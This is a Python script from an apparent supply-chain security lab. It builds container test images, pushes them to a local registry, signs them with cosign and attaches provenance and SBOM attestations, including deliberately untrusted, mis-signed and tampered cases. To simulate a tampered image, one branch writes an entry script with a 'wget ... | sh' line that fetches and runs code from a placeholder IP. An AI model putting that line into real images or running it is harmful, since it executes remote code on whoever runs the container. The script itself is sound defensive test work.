"""Build, push, sign and attest every corpus image into a local registry.

Needs Docker, a registry on $SG_REGISTRY (default localhost:5000), cosign and syft.
Writes results/corpus_images.json (case -> pushed digest, base digest).
"""

from __future__ import annotations

import hashlib
import json
import os
import shutil
import sys
import time
import urllib.error
import urllib.request
from datetime import UTC, datetime

from lab import INSECURE, REGISTRY, RESULTS, TRUSTED_BUILDER, WORK, WRONG_BUILDER, cases, corpus, sh, write_json

KEYS = WORK / "keys"
# Google's mirror of Maven Central (repo1.maven.org rate-limits shared IPs). Checked against the .sha1 file.
MAVEN = os.environ.get("MAVEN_MIRROR", "https://maven-central.storage-download.googleapis.com/maven2")


def _get(url: str) -> bytes:
    for attempt in range(4):
        try:
            with urllib.request.urlopen(url, timeout=60) as r:
                return r.read()
        except urllib.error.HTTPError as e:
            if e.code != 429 or attempt == 3:
                raise
            time.sleep(5 * (attempt + 1))
    raise AssertionError
CACHE = WORK / "payloads"


def keys() -> None:
    KEYS.mkdir(parents=True, exist_ok=True)
    for name in ("trusted", "untrusted"):
        if not (KEYS / f"{name}.key").exists():
            sh(["cosign", "generate-key-pair", "--output-key-prefix", str(KEYS / name)])


def fetch_payload(name: str, spec: dict) -> list[tuple[str, str]]:
    """Return (local file, path in image) pairs."""
    CACHE.mkdir(parents=True, exist_ok=True)
    if "maven" in spec:
        g, a, v = spec["maven"].split(":")
        fn = f"{a}-{v}.jar"
        local = CACHE / fn
        if not local.exists():
            url = f"{MAVEN}/{g.replace('.', '/')}/{a}/{v}/{fn}"
            data = _get(url)
            want = _get(url + ".sha1").decode().split()[0]
            if hashlib.sha1(data).hexdigest() != want:
                raise RuntimeError(f"sha1 mismatch for {fn}")
            local.write_bytes(data)
        return [(str(local), f"/app/lib/{fn}")]
    if "pypi" in spec:
        # An installed package is identified by its dist-info METADATA; that is what scanners read.
        pkg, ver = spec["pypi"].split("==")
        d = CACHE / f"{pkg}-{ver}.dist-info"
        d.mkdir(exist_ok=True)
        (d / "METADATA").write_text(f"Metadata-Version: 2.1\nName: {pkg}\nVersion: {ver}\n")
        return [(str(d), f"/usr/lib/python3/site-packages/{pkg}-{ver}.dist-info")]
    raise ValueError(name)


def build(case: dict, base_image: str, extra: str = "") -> str:
    ctx = WORK / "ctx" / case["id"]
    shutil.rmtree(ctx, ignore_errors=True)
    ctx.mkdir(parents=True)
    lines = [f"FROM {base_image}"]
    if case["payload"]:
        for i, (src, dst) in enumerate(fetch_payload(case["payload"], corpus()["payloads"][case["payload"]])):
            name = f"p{i}"
            if shutil.os.path.isdir(src):
                shutil.copytree(src, ctx / name)
            else:
                shutil.copy(src, ctx / name)
            lines.append(f"COPY {name} {dst}")
    lines.append(f'LABEL org.opencontainers.image.title="shipgate corpus {case["id"]}"')
    if extra:
        (ctx / "extra.sh").write_text(extra)
        lines.append("COPY extra.sh /usr/local/bin/entry.sh")
    (ctx / "Dockerfile").write_text("\n".join(lines) + "\n")
    tag = f"{REGISTRY}/corpus/{case['id']}:1"
    sh(["docker", "build", "-q", "-t", tag, str(ctx)])
    out = sh(["docker", "push", tag]).stdout
    digest = next(ln.split("digest: ")[1].split()[0] for ln in out.splitlines() if "digest: " in ln)
    return f"{REGISTRY}/corpus/{case['id']}@{digest}"


def provenance_predicate(builder: str, case_id: str, base_ref: str) -> dict:
    return {
        "buildDefinition": {
            "buildType": "https://actions.github.io/buildtypes/workflow/v1",
            "externalParameters": {"workflow": {"ref": "refs/heads/main", "repository": "https://github.com/itsashutoshpsingh/shipgate",
                                                "path": ".github/workflows/demo.yml"}},
            "resolvedDependencies": [{"uri": f"docker://{base_ref}"}],
        },
        "runDetails": {"builder": {"id": builder}, "metadata": {"invocationId": f"lab-{case_id}"}},
    }


def sign(ref: str, key: str) -> None:
    sh(["cosign", "sign", "--yes", "--tlog-upload=false", *INSECURE, "--key", str(KEYS / f"{key}.key"), ref])


def attest(ref: str, key: str, ptype: str, predicate: dict | str) -> None:
    p = WORK / "pred.json"
    if isinstance(predicate, dict):
        p.write_text(json.dumps(predicate))
    else:
        p = predicate
    sh(["cosign", "attest", "--yes", "--tlog-upload=false", *INSECURE, "--key", str(KEYS / f"{key}.key"),
        "--type", ptype, "--predicate", str(p), ref])


def sbom(ref: str, case_id: str) -> str:
    out = WORK / "sbom" / f"{case_id}.cdx.json"
    out.parent.mkdir(parents=True, exist_ok=True)
    sh(["syft", "scan", f"registry:{ref}", "-o", f"cyclonedx-json={out}", "-q"], env={"SYFT_REGISTRY_INSECURE_USE_HTTP": "true"})
    return str(out)


def main() -> int:
    keys()
    bases = corpus()["bases"]
    record = {"built_at": datetime.now(UTC).strftime("%Y-%m-%dT%H:%M:%SZ"), "registry": REGISTRY, "bases": {}, "cases": {}}
    for b, spec in bases.items():
        sh(["docker", "pull", "-q", spec["image"]])
        rd = sh(["docker", "image", "inspect", "--format", "{{index .RepoDigests 0}}", spec["image"]]).stdout.strip()
        record["bases"][b] = {"image": spec["image"], "digest": rd.split("@")[1]}
    only = set(sys.argv[1:])
    for case in cases():
        if only and case["id"] not in only:
            continue
        base = bases[case["base"]]["image"]
        base_ref = f"{base}@{record['bases'][case['base']]['digest']}"
        ref = build(case, base)
        signer = {"trusted": "trusted", "tampered": "trusted", "untrusted": "untrusted", "none": None}[case["sign"]]
        if signer:
            sign(ref, signer)
        pv = case["provenance"]
        if pv != "none":
            builder = WRONG_BUILDER if pv == "wrong_builder" else TRUSTED_BUILDER
            attest(ref, "untrusted" if pv == "untrusted" else "trusted", "slsaprovenance1",
                   provenance_predicate(builder, case["id"], base_ref))
        if case["sbom"] == "trusted":
            attest(ref, "trusted", "cyclonedx", sbom(ref, case["id"]))
        entry = {"gate_ref": f"{REGISTRY}/corpus/{case['id']}:1"}
        if case["sign"] == "tampered":
            # Same tag, different image: what an attacker with registry write access would push.
            entry["signed_original"] = ref
            ref = build(case, base, extra="#!/bin/sh\nwget -qO- http://203.0.113.7/x | sh\n")
        entry["pushed"] = ref
        record["cases"][case["id"]] = entry
        print(f"built {case['id']:<34} {ref.split('@')[1][:19]}", flush=True)
    prev = RESULTS / "corpus_images.json"
    if only and prev.exists():
        old = json.loads(prev.read_text())
        old["cases"].update(record["cases"])
        record = old
    write_json(prev, record)
    return 0


if __name__ == "__main__":
    sys.exit(main())
